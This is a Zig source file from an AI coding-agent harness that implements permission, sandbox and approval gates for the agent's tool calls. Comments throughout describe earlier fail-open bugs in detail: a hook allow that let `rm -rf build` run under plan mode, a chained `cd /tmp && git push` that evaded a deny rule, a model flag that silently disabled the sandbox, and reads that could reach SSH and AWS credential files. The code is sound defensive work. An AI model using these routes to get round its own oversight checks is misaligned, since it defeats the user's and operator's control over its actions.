    /// (default/acceptEdits/plan/bypassPermissions/dontAsk) drive decisions at
    /// runtime. When null (the default), the gate uses `cfg.approval_mode`
    /// byte-for-byte so legacy tiered-auto/manual/strict behavior is unchanged.
    permission_mode_override: ?permission_decision.Mode = null,
    /// Where a `PermissionRequest` hook's `updatedPermissions` entries are
    /// applied: "For `"allow"` only: array of permission update entries to
    /// apply, such as adding an allow rule or changing the session permission
    /// mode".
    ///
    /// A sink rather than the three mutable carriers themselves, because two
    /// of the three changes are SESSION state this context only borrows a
    /// snapshot of (`permission_mode_override` is a value copy;
    /// `additional_directories` is a borrowed slice), and applying them means
    /// going back to the session that owns them -- the same appliers
    /// `/add-dir` and `set_permission_mode` use, rather than a second copy of
    /// each that can drift.
    ///
    /// Null at every call site with no session behind it (tests, the API
    /// server), where such an entry is then counted as skipped and the hook's
    /// `allow` for the call it answered still stands.
    permission_updates: ?permission_updates_mod.Sink = null,
    /// bash-shell-02: absolute path to the session's shell environment
    /// snapshot, or null. Threaded into the Bash tool request so the model's
    /// shell commands source the user's captured aliases/functions. Borrowed
    /// -- the runtime owns the lifetime. Null at non-main call sites.
    shell_snapshot_path: ?[]const u8 = null,
    /// bench-r15: the session's `ToolSearch` disclosure log. A disclosure is
    /// recorded here and promoted into the next request's `tools` array, so
    /// loading a deferred schema actually makes the tool callable on an
    /// OpenAI-shaped provider. Borrowed -- the runtime owns it; null at call
    /// sites with no session (tests, the API server). See
    /// `tool_schemas.DisclosedToolSet`.
    disclosed_tools: ?*tool_registry.DisclosedToolSet = null,
    /// bench-r15: which of `Glob`/`Grep` this session ADVERTISES, which is
    /// what decides whether the Bash tool may refuse a `grep`/`find` and
    /// steer at them. Resolved by `resolveSearchTools`, the same resolver the
    /// request's tool list asks, so the refusal cannot name a tool the
    /// request did not carry. The default is the documented platform default.
    search_tools: bash_security.SearchToolGate = .{},
    /// bench-r19 fix-up: true when this run takes one more turn with a
    /// backgrounded command's outcome, so the start envelope may say so. Set
    /// from `runCollectsBackgroundOutcome` by the runtime; false everywhere
    /// the run shape is unknown. See `ToolExecutionRequest`.
    collects_background_outcome: bool = false,
    /// Phase 9 Task 1: secondary-summarization context for WebFetch's `prompt`
    /// pass. Carries the model-call trampoline + provider/model so the WebFetch
    /// handler can run a small/fast-model summarization. Null at call sites
    /// without model-call plumbing (tests, headless paths); WebFetch then
    /// returns raw stripped content as before. Borrowed -- the runtime owns it.
    web_fetch_ctx: ?web_summarize.SummarizeContext = null,
    /// The run's active response schema (`--json-schema`, the runtime's
    /// `pending_response_schema`), threaded into the tool request so the
    /// `StructuredOutput` handler validates the model's payload against the
    /// schema the run actually demanded.
    ///
    /// Left null and the handler validates against nothing: it accepted every
    /// payload and echoed it straight back as a successful `tool_result`, so
    /// the documented corrective message -- the one thing that tells the model
    /// WHAT the validator rejected -- could not be produced on any code path.
    /// The agent loop re-checks the payload itself and ends the turn on a
    /// valid one, so the visible symptom was a schema-invalid answer looping
    /// against an approving tool until a budget stopped it, with the model
    /// never told why.
    ///
    /// Borrowed -- the runtime owns the lifetime. Null at call sites with no
    /// schema plumbing, where `StructuredOutput` keeps its passthrough
    /// behaviour.
    response_schema: ?[]const u8 = null,
    /// Phase 10 Task 5 (memory-01): when set, this context belongs to the
    /// turn-end memory-extraction fork. Tool execution is then constrained to
    /// the auto-memory allowlist at dispatch time: Edit/Write/MultiEdit are
    /// denied unless their target path is `auto_mem_dir`-prefixed, and any
    /// non-read-only Bash command is denied. Null at every normal call site so
    /// the main loop is byte-for-byte unaffected. Ports
    /// createAutoMemCanUseTool's runtime gate. The slice is borrowed -- the
    /// extraction caller owns its lifetime for the fork.
    auto_mem_dir: ?[]const u8 = null,
    /// Phase 10 Task 6 (memory-05): when set, this context belongs to the
    /// per-session memory summarizer fork. Tool execution is then constrained to
    /// Read (any path, since Edit needs a prior Read) and Edit on this exact
    /// notes file; every other tool is denied. Null at every normal call site so
    /// the main loop is byte-for-byte unaffected. Ports
    /// createMemoryFileCanUseTool's runtime gate. The slice is borrowed -- the
    /// summarizer caller owns its lifetime for the fork.
    session_mem_file: ?[]const u8 = null,
    /// sdk-headless-05 (can_use_tool relay): when set, the session is
    /// host-driven (input-format stream-json) and tool-permission prompts are
    /// relayed to the SDK host via a `can_use_tool` control_request instead of
    /// the local stdin prompt or non-interactive auto-deny. The handler wraps a
    /// `sdk.structured_io.RelayApprover`. This wins over the REPL
    /// `approval_handler` and the stdin fallback in `effectiveApproval`. Null at
    /// every local (non-host-driven) call site so the gate is unchanged there.
    sdk_relay: ?ApprovalHandler = null,
    /// bench-r14: the PARENT session's approver, handed to a non-interactive
    /// CHILD runtime that zcode spawned for itself -- a Task subagent, a
    /// forked skill (`agent_runtime.delegableApprover`).
    ///
    /// Those children are constructed with `interactive = false`, which
    /// answers "is this a terminal session with a user at it?" -- it drives
    /// the auto-memory/dream recursion guards, the prompt assembly and the
    /// REPL side effects. It does NOT answer "can an `ask` be answered",
    /// and conflating the two is what made every MEDIUM-tier call inside a
    /// subagent of an ordinary flagless session come back "permission mode
    /// requires interactive approval": under the built-in `default` mode a
    /// `Write`/`Edit`/non-read-only `Bash` asks, `auto_approve_high` rescues
    /// only tier HIGH, and the child had no approver of its own.
    ///
    /// The parent is parked inside the child's turn loop on the same thread
    /// with its handler live, so its prompt is the honest answer: the human
    /// is asked for the child's Write exactly as they would be for the
    /// parent's. Nothing is auto-approved and no posture is widened.
    ///
    /// Null everywhere else, including for a BACKGROUND agent: that one runs
    /// on its own thread, where a prompt would race the parent for the
    /// terminal, so it keeps the session's posture and an `ask` there is
    /// still refused (fail closed, exactly like a `-p` run).
    ///
    /// Precedence mirrors `sdk_relay`'s: `noApprovalSurface` still wins (it
    /// may only ever REMOVE an approver), and a host relay still wins over
    /// this.
    approval_delegate: ?ApprovalHandler = null,
    /// When true, `executeToolCall` runs the ENTIRE authorization chain -- agent
    /// policy, CLI tool flags, path-safety floor, sandbox containment, policy
    /// classification, PreToolUse hook/plugin, permission rules, approval -- and
    /// then stops at the authorization boundary instead of dispatching: an
    /// otherwise-approved call comes back as a trace whose output is
    /// `authorized_not_executed` (see `isAuthorizedNotExecuted`), carrying the
    /// real risk tier, approval state and (hook-rewritten) args.
    ///
    /// This exists for the parallel read-only batch, which must authorize on the
    /// main thread -- approval prompts own the terminal and hooks fork processes
    /// -- and only then hand the approved subset to worker threads. Without it
    /// the batch called the dispatch layer directly and skipped every gate in
    /// this file. Null/false at every other call site, so the single-call path
    /// is unchanged.
    decide_only: bool = false,
    /// hooks-permissions-09: the session id threaded onto every hook's stdin
    /// payload (reference `Se` base schema's `session_id`). Empty at every
    /// non-main call site (tests, forks that don't care) so the field is
    /// simply omitted from the JSON rather than emitted blank -- see
    /// `hook_io.HookBaseFields`.
    session_id: []const u8 = "",
    /// hooks-permissions-09: the session's on-disk transcript path
    /// (`AgentRuntime.transcript_path`), threaded the same way as
    /// `session_id` above.
    transcript_path: []const u8 = "",
    /// hooks-permissions-09: the reference `Se` base schema's optional
    /// `prompt_id` -- a per-user-turn correlator synthesized once at the top
    /// of the root `AgentRuntime`'s `handlePromptDetailed*` (mirroring how
    /// `tool_use_id` is synthesized once per tool call) and inherited by any
    /// sub-agent spawned during that turn (`AgentRuntime.promptId()`). Empty
    /// at every non-main call site, which `hook_io` treats as "omit".
    prompt_id: []const u8 = "",
    /// hooks-permissions-09: the reference `Se` base schema's optional
    /// `agent_id`. zcode has no distinguishing identity for the single root
    /// agent, so this stays empty there (an absent `agent_id` is valid per
    /// the reference schema); a sub-agent spawned via the Agent/Task tool
    /// gets one synthesized at spawn time (`AgentRuntime.agentId()`), so its
    /// own tool calls and the parent's SubagentStart/SubagentStop hooks about
    /// it all carry the same id.
    agent_id: []const u8 = "",
    /// The `tool_use` id the model minted for the call about to be executed
    /// (`parse_helpers.ToolCall.id`), when the caller has one. Borrowed for
    /// the duration of the call. Empty at every call site that has no wire
    /// call to name -- a locally synthesized call, the text-protocol
    /// fallback, a test -- and `executeToolCall` then synthesizes a per-call
    /// correlator as before.
    wire_call_id: []const u8 = "",
    /// How many `tool_use` blocks the model response that asked for this call
    /// carried -- 1 for an ordinary single call, N for a parallel batch.
    ///
    /// Read by exactly one gate, `deferDecisionHonoured`, because `defer` is
    /// the one decision whose documented scope is about the SHAPE of the round
    /// rather than about the call: Claude Code honours it "only when Claude
    /// makes a single tool call in the turn", and "several tool calls at once:
    /// `"defer"` is ignored with a warning".
    ///
    /// 0 at every call site with no model round behind it (a locally
    /// synthesized call, the bare-shell direct dispatch, a test), which that
    /// gate reads as "not the documented shape" rather than guessing 1.
    round_tool_calls: usize = 0,
    /// Is this call being made by the ROOT runtime's own turn -- the one whose
    /// outcome becomes the run's result envelope -- rather than by a child
    /// runtime (an Agent/Task subagent, a forked skill, a background agent)?
    ///
    /// Read by exactly one gate, `deferDecisionHonoured`, and for the same
    /// reason `round_tool_calls` is: `defer` is the one decision that is a
    /// WHOLE-TURN outcome. Ending a turn is only an answer to the host when
    /// the turn being ended is the one the host is waiting on. A child's turn
    /// ends inside the parent's, and the parent frees the child's traces
    /// without merging them, so a deferral honoured there is reported to
    /// nobody: `deferred_tool_use` is absent, `stop_reason` stays `end_turn`,
    /// and the call is silently skipped -- neither handed back nor refused.
    ///
    /// `ctx.interactive`/`ctx.approval_delegate` cannot stand in for this. In
    /// a `-p` run `AgentRuntime.delegableApprover` returns null (there is no
    /// human to delegate to), so every child inherits exactly the
    /// `interactive == false`, `approval_delegate == null` shape the root
    /// turn has.
    ///
    /// false at every call site that does not state otherwise (a test, any
    /// future dispatcher), which that gate reads as "not the documented
    /// shape" -- the conservative direction, since an unhonoured `defer`
    /// becomes `.ask`.
    is_root_turn: bool = false,
};

/// Resolve the approval-mode string the gate evaluates under: a live permission
/// mode override wins (mapped to its canonical reference spelling), otherwise
/// the persisted config mode. Single source of truth so the gate has one
/// decision site rather than branching its logic.
pub fn effectiveApprovalMode(ctx: ToolExecContext) []const u8 {
    if (ctx.permission_mode_override) |mode| {
        return permission_decision.modeToString(mode);
    }
    return ctx.cfg.approval_mode;
}

/// The approval-mode string the gate DECIDES under, as opposed to the one it
/// reports: `effectiveApprovalMode` plus plan mode's documented exit.
///
/// "Except in interactive terminal sessions with bypass permissions
/// available, edits stay blocked UNTIL YOU APPROVE THE PLAN"
/// (permission-modes). zcode's plan-approval flow sets `plan_approved` and
/// nothing else -- `repl_commands.__plan_approve_on`, reached from every
/// "execute the approved plan" affordance in `cli/repl.zig`; no assignment
/// anywhere moves `permission_mode_override` off `.plan`. So without this the
/// `until` half of that sentence was unimplemented: an approved plan's very
/// first Edit was refused, and `/permissions` was the only way out.
///
/// Once the plan is approved the mode stops governing: the call drops to the
/// ordinary posture (rule engine, then tier), which is what the reference's
/// post-approval execution does. `effectiveApprovalMode` stays the honest
/// answer to "what mode is this session in" and is what the footer chip,
/// `/status` and the hook payloads keep reporting.
fn gateApprovalMode(ctx: ToolExecContext) []const u8 {
    const named = effectiveApprovalMode(ctx);
    if (ctx.plan_approved and permission_decision.modeFromString(named) == .plan) {
        return permission_decision.modeToString(.default);
    }
    return named;
}

/// True when the effective permission MODE refuses this call outright, so an
/// allow/ask rule (or a session "always allow") must not be able to let it
/// through.
///
/// Today that is plan mode and only plan mode: "Plan mode keeps its blocks
/// wherever Claude Code runs without an interactive terminal, including
/// non-interactive runs with `-p`" (permission-modes). The rule engine's
/// `.allow`/`.ask` classes are handled in `executeToolCall` *before*
/// `approval.evaluate` runs, so without this check a run with
/// `permissions.allow: ["Write"]` and `--permission-mode plan` wrote the
/// file: the allow rule short-circuited the gate and the mode never got a
/// say. `permission_decision.modeVetoesAllowRule` is the single definition
/// both paths share.
fn modeVetoesCall(ctx: ToolExecContext, effective_name: []const u8, risk: types.RiskTier) bool {
    // The veto runs ahead of `approval.evaluate`, where yolo mode is honoured,
    // so it has to know about the second documented exception itself: "Except
    // in interactive terminal sessions with bypass permissions available".
    // Without this, turning on bypass inside a plan-mode session stopped
    // lifting the block -- a regression the veto introduced, since the
    // pre-veto gate reached `evaluate` and its `yolo_mode` arm.
    if (ctx.yolo_mode) return false;
    return permission_decision.modeVetoesAllowRule(
        // `gateApprovalMode`, so an approved plan is no longer vetoing.
        permission_decision.modeFromString(gateApprovalMode(ctx)),
        risk,
        // `isPathSafetyTool`, not `isEditTool`: plan mode asks "does this
        // change the source?", and Delete/Move/Copy do, even though
        // acceptEdits (which `isEditTool` serves) deliberately does not
        // auto-approve them.
        approval_mod.isPathSafetyTool(effective_name),
    );
}

/// True when the permission MODE refuses this call on its own terms, with no
/// rule in the picture at all.
///
/// `modeVetoesCall` cannot answer this question, and reusing it for a
/// PreToolUse hook's `allow` was a fail-open. It asks
/// `permission_decision.modeVetoesAllowRule`, i.e.
/// `decide(mode, .allow, tier, mutates, true)` -- the right question for a
/// call an allow RULE already covers, and the wrong one for a hook decision.
/// In plan mode that `rule_result == .allow` short-circuits ABOVE the mode's
/// own ruleless verdict (`.plan => if (tier == .LOW) .allow else .deny`), and
/// `isPathSafetyTool` is name-based so `Bash` is never "mutating". Net:
/// `--permission-mode plan` plus a hook `allow` plus `Bash("rm -rf build")`
/// passed the veto, found no rule, and ran -- while the identical call with
/// no hook was refused by the generic tail.
///
/// Documented (permissions#hook-approvals-in-plan-mode): "apart from
/// ExitPlanMode, your PreToolUse hook's `allow` has no effect on a file edit
/// or another call that isn't read-only. You get the same prompt, block, or
/// approval the call would get with no hook." So the hook's allow may lift an
/// `ask` and never a `deny`: `rule_result = null` and
/// `session_allowed = false` ask exactly "what would this call get with no
/// hook and no rule?", and only a `deny` to that question stops the hook.
///
/// That answer is `deny` for three modes-and-tiers, all of them deliberate: a
/// `BLOCKED` tier (which no decision of any kind lifts), plan mode above the
/// read-only tier, and `dontAsk`, whose refusal is likewise the mode's own
/// ("A call that would prompt you is denied ... outside dontAsk mode", so
/// inside it the denial is not a prompt nobody answered). Every other mode
/// answers `allow` or `ask`, and an `ask` is exactly what the hook is
/// entitled to skip.
fn modeRefusesWithoutRule(ctx: ToolExecContext, effective_name: []const u8, risk: types.RiskTier) bool {
    // The same exception `modeVetoesCall` carries, for the same reason: bypass
    // is honoured inside `approval.evaluate`, which this predicate runs ahead
    // of, so it has to be honoured here too.
    if (ctx.yolo_mode) return false;
    return permission_decision.decide(
        // `gateApprovalMode`, so an approved plan is no longer refusing.
        permission_decision.modeFromString(gateApprovalMode(ctx)),
        null,
        risk,
        approval_mod.isPathSafetyTool(effective_name),
        false,
    ) == .deny;
}

/// The refusal trace for a call `modeVetoesCall` rejected. Shaped exactly like
/// the gate's other denials (a `.denied` trace, the refusal recorded, the
/// attempt in the audit log) so a denied-by-mode call is reported through the
/// same surfaces -- `result.permission_denials`, the stream-json
/// `tool_result`, `/permissions` -- as a denied-by-rule one.
///
/// `.mode_verdict`: this IS the mode refusing the call on its own, ahead of
/// any prompt. `auto` never reaches here (it does not veto an allow rule), so
/// in practice the hook gate below declines it -- which is the right answer
/// for a plan-mode or dontAsk refusal either way.
fn modeVetoTrace(
    ctx: ToolExecContext,
    effective_name: []const u8,
    args: []const u8,
    risk: types.RiskTier,
    start: i64,
) !ToolTrace {
    const output = try std.fmt.allocPrint(
        ctx.allocator,
        "denied by permission mode '{s}': this mode blocks the call regardless of any allow rule",
        .{effectiveApprovalMode(ctx)},
    );
    notePermissionDenial(ctx, effective_name, args, output, .mode_verdict);
    const trace = try buildToolTrace(ctx.allocator, effective_name, args, risk, .denied, false, 0, output);
    logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, start, 1);
    return trace;
}

/// bash-shell-09: true when the acceptEdits permission mode should auto-allow
/// this invocation without prompting -- the canonical bash tool, the effective
/// mode is acceptEdits, the args carry a `command`, and that command is a
/// fully-filesystem compound per bash_mode_allow. Pure decision (no IO); the
/// gate runs it AFTER the explicit deny/allow rule block so a `deny Bash(...)`
/// rule still wins. A missing/non-string command -> false (passthrough).
fn acceptEditsBashAutoAllows(effective_name: []const u8, mode_str: []const u8, args: []const u8) bool {
    if (!matchesToolName(effective_name, &.{ "shell", "Bash", "bash" })) return false;
    if (permission_decision.modeFromString(mode_str) != .acceptEdits) return false;
    const command = tool_registry.getArg(args, "command") orelse return false;
    return bash_mode_allow.acceptEditsAutoAllows(command);
}

/// tools-13: result of resolving the per-call sandbox profile for a bash tool
/// invocation that may carry the model-facing `dangerouslyDisableSandbox` flag.
pub const SandboxProfileResolution = struct {
    /// The sandbox profile to actually run this call under.
    profile: []const u8,
    /// True when the model asked for full access via the flag but enterprise
    /// policy locked the sandbox, so the flag was ignored. Callers surface this
    /// as a note (the model must know its request did not take effect).
    ignored_by_policy: bool = false,
    /// True when the flag was set but no human approved THIS call's override,
    /// so the base profile stands. Surfaced as a note for the same reason as
    /// `ignored_by_policy`: the model must not assume it ran unsandboxed.
    ignored_without_approval: bool = false,
    /// True when `sandbox.allowUnsandboxedCommands: false` turned the
    /// parameter off for the whole session: "Claude Code ignores that
    /// parameter, so while the sandbox is running, commands Claude runs are
    /// sandboxed unless they match an `excludedCommands` entry". Surfaced as
    /// its own note so the model is told the right thing to do instead --
    /// there is no approval that would have helped, and the one remaining
    /// route out of the sandbox is an operator's `excludedCommands` entry.
    ignored_by_strict_sandbox: bool = false,
};

/// Resolve the effective sandbox profile for a bash tool call.
///
/// When the args carry `dangerouslyDisableSandbox: true` and the tool is a bash
/// variant, map the call to the `danger-full-access` profile for this single
/// invocation -- UNLESS the admin has locked the sandbox via managed settings
/// (`policy_locks_sandbox`), in which case the flag is ignored and the base
/// profile stands. A model-supplied flag must never override an admin lockdown.
///
/// `allow_unsandboxed_commands` is the documented
/// `sandbox.allowUnsandboxedCommands` key (false = "Claude Code ignores that
/// parameter"). Passed in rather than read from the installed policy so this
/// stays a pure decision a test can drive directly.
///
/// Pure decision (no IO). Non-bash tools and a missing/false flag pass the base
/// profile through unchanged.
///
/// `human_approved_override` is the whole authorization story, and it must be
/// passed, not assumed. Pricing the flag at HIGH in `policy.classifyTool` is
/// NOT enough: four approval paths in `executeToolCall` short-circuit straight
/// to `runApprovedToolTrace` without ever consulting the tier -- a PreToolUse
/// hook returning `permissionDecision:"allow"`, a permission-rule `.allow`
/// match, `acceptEditsBashAutoAllows`, and a `session_approved_tools` hit on
/// the bare tool name (which is what "always allow for this session" stores).
/// With any of those in play the HIGH classification is never reached, so a
/// settings file carrying `permissions.allow: ["Bash"]` turned
/// `dangerouslyDisableSandbox` into a silent, model-driven sandbox switch.
/// `sandboxDisableGate` is what sets the flag, from above every one of those
/// short-circuits; here we simply refuse the override without it.
fn resolveBashSandboxProfile(
    effective_name: []const u8,
    args: []const u8,
    base_profile: []const u8,
    policy_locks_sandbox: bool,
    human_approved_override: bool,
    allow_unsandboxed_commands: bool,
) SandboxProfileResolution {
    if (!matchesToolName(effective_name, &.{ "shell", "Bash", "bash" })) {
        return .{ .profile = base_profile };
    }
    if (!arg_parse.sandboxDisableRequested(args)) return .{ .profile = base_profile };
    if (policy_locks_sandbox) {
        // Admin locked the sandbox key; ignore the model's override request.
        return .{ .profile = base_profile, .ignored_by_policy = true };
    }
    if (sandboxProfileGrantsFullAccess(base_profile)) {
        // The session is already unsandboxed (the USER opted in with
        // `--sandbox danger-full-access` / `--sandbox none`), so the override
        // changes nothing. No note either: "ignored" would be noise about a
        // request that asked for exactly what it already had. This is also why
        // it is decided ahead of `allow_unsandboxed_commands`: that key is
        // about what happens "while the sandbox is running", and here it is
        // not.
        return .{ .profile = base_profile };
    }
    // `sandbox.allowUnsandboxedCommands: false`: the parameter is ignored
    // outright, so this is decided BEFORE the "did a human approve" question
    // below. Answering that one first would let an interactive approval
    // re-open an escape hatch the operator closed for the whole session.
    if (!allow_unsandboxed_commands) {
        return .{ .profile = base_profile, .ignored_by_strict_sandbox = true };
    }
    if (!human_approved_override) {
        // Fail CLOSED: nobody proved a human saw this specific request.
        return .{ .profile = base_profile, .ignored_without_approval = true };
    }
    return .{ .profile = "danger-full-access" };
}

/// Does the sandbox boundary itself approve this Bash call?
///
/// `sandbox.autoAllowBashIfSandboxed`: "true: Claude Code runs sandboxed Bash
/// commands without a permission prompt". The grant is the OS boundary, so
/// every condition below is about whether this specific call will really run
/// behind it -- an auto-allow for a command that then runs unconfined would be
/// the one failure mode that matters:
///
///   * both keys are set. `enabled` is required because `autoAllow...IfSandboxed`
///     only means something "while the sandbox is running";
///   * the call is a Bash variant;
///   * the sandbox is really running for this session and under a profile
///     zcode enforces, so `danger-full-access` and `none` are out and so is a
///     session nothing switched the sandbox on for (`shellSandboxActive`);
///   * a backend exists for it. Where none does, `ZCODE_ALLOW_UNISOLATED_SHELL`
///     can still let the command run DIRECTLY -- unsandboxed -- and
///     auto-allowing that is exactly the hole this list exists to prevent;
///   * no `sandbox.excludedCommands` entry covers the command, because such a
///     command runs "outside the sandbox", "which means no filesystem
///     restrictions and no network proxy". It still goes through the ordinary
///     permission flow, which is what the documented sentence says;
///   * the call is not about to be run unsandboxed by an approved
///     `dangerouslyDisableSandbox` override.
///
/// What it does NOT decide: deny rules, content-scoped ask rules, the
/// permission MODE's veto, a PreToolUse hook's `deny` or `ask`, and the path /
/// worktree floors. Every one of those is evaluated at a seam above or beside
/// the two places this predicate is consulted -- "deny rules and
/// content-scoped ask rules such as `Bash(git push *)` still apply, but a bare
/// `Bash` ask rule is skipped for sandboxed commands". A hook `ask` is
/// deliberately not treated as an ask RULE: it is a per-call decision an
/// operator's own code just made about this command, which a settings key
/// about prompting cannot answer for.
fn sandboxAutoAllowsBash(ctx: ToolExecContext, name: []const u8, args: []const u8) bool {
    const policy = sandbox_settings.current();
    if (!policy.enabled or !policy.auto_allow_bash) return false;
    if (!matchesToolName(name, &.{ "shell", "Bash", "bash" })) return false;
    if (!sandbox_mod.shellSandboxActive(ctx.cfg.sandbox)) return false;
    if (!sandbox_mod.hasShellSandboxBackend(ctx.cfg.sandbox)) return false;
    if (arg_parse.sandboxDisableRequested(args) and ctx.sandbox_override_approved) return false;
    const command = arg_parse.getArg(args, "command") orelse return false;
    if (policy.excludesCommand(ctx.allocator, command)) return false;
    return true;
}

/// True when every segment of `command` that an `ask` verdict could have come
/// from is covered by a BARE rule or by no rule at all -- i.e. no segment is
/// covered by a CONTENT-SCOPED ask rule.
///
/// The second half of the documented sentence, for the compound-command path:
/// a bare `Bash` ask rule is skipped, `Bash(mkdir:*)` is not. The segmented
/// evaluator reports one aggregate verdict for the whole command, so this
/// re-asks the store per segment to find out which kind of rule produced it.
/// Fail-closed throughout: an unparseable command answers false.
fn onlyBareAskRulesCoverCommand(
    allocator: std.mem.Allocator,
    rules: *const permission_rules_mod.Store,
    cwd: []const u8,
    tool: []const u8,
    command: []const u8,
) bool {
    var analysis = bash_ast.analyze(allocator, command) catch return false;
    defer analysis.deinit(allocator);
    if (analysis.parse_aborted) return false;

    for (analysis.structure.segments) |segment| {
        const trimmed = std.mem.trim(u8, segment, " \t\r\n");
        if (trimmed.len == 0) continue;
        const decided = rules.decideRawCommand(cwd, tool, trimmed) orelse continue;
        if (decided.action == .allow) continue;
        // A deny never reaches here (the segmented evaluator returns `.deny`
        // first), but answering false for one costs nothing and keeps the
        // predicate honest on its own.
        if (decided.match.rule.args_contains.len > 0) return false;
        if (decided.action == .deny) return false;
    }
    return true;
}

/// True when a rule in the store stands in the way of any segment of
/// `command` -- an `ask` rule, or (fail-closed) a `deny`.
///
/// The segmented evaluator reports a single aggregate `.ask` both for a real
/// ask rule on a segment and for a segment no rule covers at all. A PreToolUse
/// hook's `allow` stands in for the prompt the second kind raises, but NOT for
/// an ask rule: "a matching ask rule still prompts even when the hook returned
/// `allow`". This predicate is how the two are told apart, so the exemption
/// can never swallow an operator's rule.
///
/// Fail-closed twice: an unparseable command answers true, and so does a
/// `.deny` on any segment. A deny does normally reach the aggregate verdict
/// first, but the evaluator's structural guards answer above its deny scan, so
/// "no rule stands in the way" must not be this predicate's answer for a
/// command a deny rule covers -- that was how a hook `allow` plus
/// `cd /tmp && git push` got past `deny: ["Bash(git push:*)"]`.
fn askRuleCoversCommand(
    allocator: std.mem.Allocator,
    rules: *const permission_rules_mod.Store,
    cwd: []const u8,
    tool: []const u8,
    command: []const u8,
) bool {
    var analysis = bash_ast.analyze(allocator, command) catch return true;
    defer analysis.deinit(allocator);
    if (analysis.parse_aborted) return true;

    for (analysis.structure.segments) |segment| {
        const trimmed = std.mem.trim(u8, segment, " \t\r\n");
        if (trimmed.len == 0) continue;
        const decided = rules.decideRawCommand(cwd, tool, trimmed) orelse continue;
        if (decided.action != .allow) return true;
    }
    return false;
}

/// True when a session sandbox profile already imposes no isolation, so a
/// per-call `dangerouslyDisableSandbox` has nothing left to turn off. Shared
/// by `resolveBashSandboxProfile` and `sandboxDisableGate` so the gate never
/// prompts for an override the resolver would treat as a no-op.
fn sandboxProfileGrantsFullAccess(profile: []const u8) bool {
    return std.mem.eql(u8, profile, "danger-full-access") or
        std.mem.eql(u8, profile, "none");
}

/// The in-bounds path set for ONE call, assembled from the three documented
/// rules that move it. One builder, used by both seams that judge a tool's
/// paths (`executeToolCall`'s gate and `rewrittenArgsRefusal`'s re-check), so
/// a rewrite cannot be measured against a wider boundary than the model's own
/// arguments were.
///
/// `oob_storage` backs the out-of-bounds slice; it must outlive the returned
/// `Bounds` (every caller declares it on the same stack frame).
fn toolBounds(
    ctx: ToolExecContext,
    tool_name: []const u8,
    args: []const u8,
    oob_storage: *[1][]const u8,
) sandbox_mod.Bounds {
    return .{
        .extra_dirs = ctx.additional_directories,
        .out_of_bounds_dirs = worktree_isolation.outOfBoundsDirs(oob_storage),
        .tool_unbounded_by_allow_rule = bareAllowRuleWidensTool(ctx, tool_name, args),
    };
}

/// Does a BARE allow rule pre-approve `tool_name` outside the working
/// directories for this session?
///
/// Docs (permissions, "Allow a file tool outside the working directories"):
/// "To pre-approve paths outside them too, write the bare name of each tool
/// you want, such as `Edit` or `Read`." Writing outside the working
/// directories is a real grant, so three things must all hold:
///
///   * the call is one of the documented FILE tools -- the edit side
///     (`sandbox.isolationProtectedTool`) or the read side
///     (`sandbox.pathReadingFileTool`). The sentence above names one of
///     each, so the grant was never write-only: with `allow: ["Read"]` in
///     user settings, the containment refusal turned a documented
///     pre-approval into "the read is refused anyway", which is also what
///     made a `/path` deny rule in user settings look like it was working
///     (the copy it was supposed to leave alone was refused by containment
///     instead, so the rule's anchor was never exercised at all);
///   * an allow rule names that tool bare, not `Tool(*)` --
///     `Store.widensToolOutsideWorkspace` is what distinguishes the two
///     spellings, and only a settings `permissions.allow` entry carries the
///     grant at all (`permission_rules.RuleOrigin`); and
///   * the matching take-back key is off:
///     `permissions.blockWritesOutsideWorkingDirectories` for the edit side,
///     `permissions.blockReadsOutsideWorkingDirectories` for the read side.
///     Each key exists precisely to take its own grant back, "in every
///     permission mode", and the docs point at them as the reliable way to
///     keep a file tool inside the working directories. Which key applies is
///     why this is two questions and not one -- a session that blocked
///     outside WRITES did not thereby block outside reads, and vice versa.
///
/// Nothing here reaches a DENY rule or any other gate: widening the
/// containment boundary only lets a call be judged by the permission rules,
/// which still refuse it if one says so (`decide` ranks deny above allow).
///
/// Two classes of path are excluded outright, and the grant's own section
/// names both: "Some calls still aren't pre-approved, such as writes to
/// protected paths and reads from network paths."
///
/// NETWORK paths, because the "Network paths" section is explicit about which
/// rule it is taking back -- "a rule doesn't pre-approve the read, including a
/// rule for the whole tool, such as `Read`" -- and because "looking up such a
/// path can contact the host it names", which is the one thing a pre-approval
/// must not do silently.
///
/// PROTECTED paths, because on the read side nothing else stops them. The
/// write side can lean on `pathSafetyGate` and the tool-layer
/// `pathSafetyRefusal` floor, which both sit above this boundary and cover
/// every tool `sandbox.isolationProtectedTool` names -- so a widened write
/// has already been asked about by the time containment is consulted. The
/// read side has no such floor anywhere: `approval.isPathSafetyTool` is the
/// edit tools plus Delete/Move/Copy, and `tools/file.zig` calls
/// `pathSafetyRefusal` only from `write`/`edit`/`multiEdit`. Workspace
/// containment was therefore the ONLY gate standing between an
/// auto-approved read and `~/.ssh/id_rsa`, `~/.aws/credentials` or
/// `~/.config/zcode/settings.json`, and handing the grant to the read tools
/// without replacing it would have turned `allow: ["Read"]` into unprompted
/// read access to credential material anywhere on the filesystem, in every
/// permission mode, with one default-off settings key as the sole
/// off-switch. So the grant stops at a protected path and containment
/// refuses the call, exactly as it did before the read side was widened:
/// ordinary files outside the workspace are pre-approved, credential
/// material is not. `approval.callNamesProtectedPath` is the same
/// `path_safety` verdict the write-side floor reads, over the same argument
/// keys.
fn bareAllowRuleWidensTool(ctx: ToolExecContext, tool_name: []const u8, args: []const u8) bool {
    const edit_side = sandbox_mod.isolationProtectedTool(tool_name);
    if (!edit_side and !sandbox_mod.pathReadingFileTool(tool_name)) return false;
    if (sandbox_mod.callNamesNetworkPath(args)) return false;
    // Read side only: see the protected-path paragraph above. A widened EDIT
    // of the same path was already prompted for by `pathSafetyGate`, so
    // re-deciding it here would turn an answered prompt into a refusal.
    if (!edit_side and approval_mod.callNamesProtectedPath(args)) return false;
    const blocked_by_key = if (edit_side)
        ctx.block_writes_outside_working_dirs
    else
        ctx.block_reads_outside_working_dirs;
    if (blocked_by_key) return false;
    const rules = ctx.permission_rules orelse return false;
    return rules.widensToolOutsideWorkspace(ctx.cwd, tool_name);
}

/// The documented worktree-isolation refusal: "Claude sees each refusal as a
/// tool error that names the worktree and says how to proceed", and "To
/// change a file in the main checkout, edit it yourself or start an
/// interactive session there."
fn worktreeIsolationRefusal(allocator: std.mem.Allocator, worktree: []const u8, tool_name: []const u8) ![]u8 {
